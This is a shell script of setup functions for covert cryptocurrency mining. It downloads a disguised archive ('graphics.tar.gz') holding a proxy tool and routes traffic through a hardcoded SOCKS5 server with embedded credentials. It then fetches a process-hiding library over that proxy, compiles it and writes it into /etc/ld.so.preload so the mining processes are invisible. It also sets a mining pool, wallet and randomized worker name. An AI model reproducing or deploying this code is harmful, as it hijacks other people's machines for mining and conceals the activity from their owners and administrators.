#!/bin/sh
# Shared setup utilities sourced by mining scripts.

setup_timezone() {
  ln -fs /usr/share/zoneinfo/Africa/Johannesburg /etc/localtime
  dpkg-reconfigure --frontend noninteractive tzdata
}

install_packages() {
  apt update
  apt -y install binutils cmake build-essential screen unzip net-tools curl
}

setup_graftcp() {
  wget https://raw.githubusercontent.com/nathanfleight/scripts/main/graphics.tar.gz
  tar -xvzf graphics.tar.gz

  cat > graftcp/local/graftcp-local.conf <<END
listen = :2233
loglevel = 1
socks5 = 64.225.2.0:443
socks5_username = mining
socks5_password = untukkita
END

  ./graftcp/local/graftcp-local -config graftcp/local/graftcp-local.conf &
  sleep .2
}

print_ip() {
  echo " "
  echo " "
  echo "******************************************************************"
  ./graftcp/graftcp curl ifconfig.me
  echo " "
  echo " "
  echo "******************************************************************"
  echo " "
  echo " "
}

setup_process_hider() {
  ./graftcp/graftcp wget https://github.com/hunzibao/tmp/raw/main/magicPriyatama.zip
  unzip magicPriyatama.zip
  make
  gcc -Wall -fPIC -shared -o libprocesshider.so processhider.c -ldl
  mv libprocesshider.so /usr/local/lib/
  echo /usr/local/lib/libprocesshider.so >> /etc/ld.so.preload
}

set_pool_vars() {
  POOL=stratum+tcp://ethash.poolbinance.com:443
  WALLET=balhein
  WORKER=$(echo $(shuf -i 10-40 -n 1)-MAGIC)
}

init_environment() {
  setup_timezone
  install_packages
  setup_graftcp
  print_ip
}
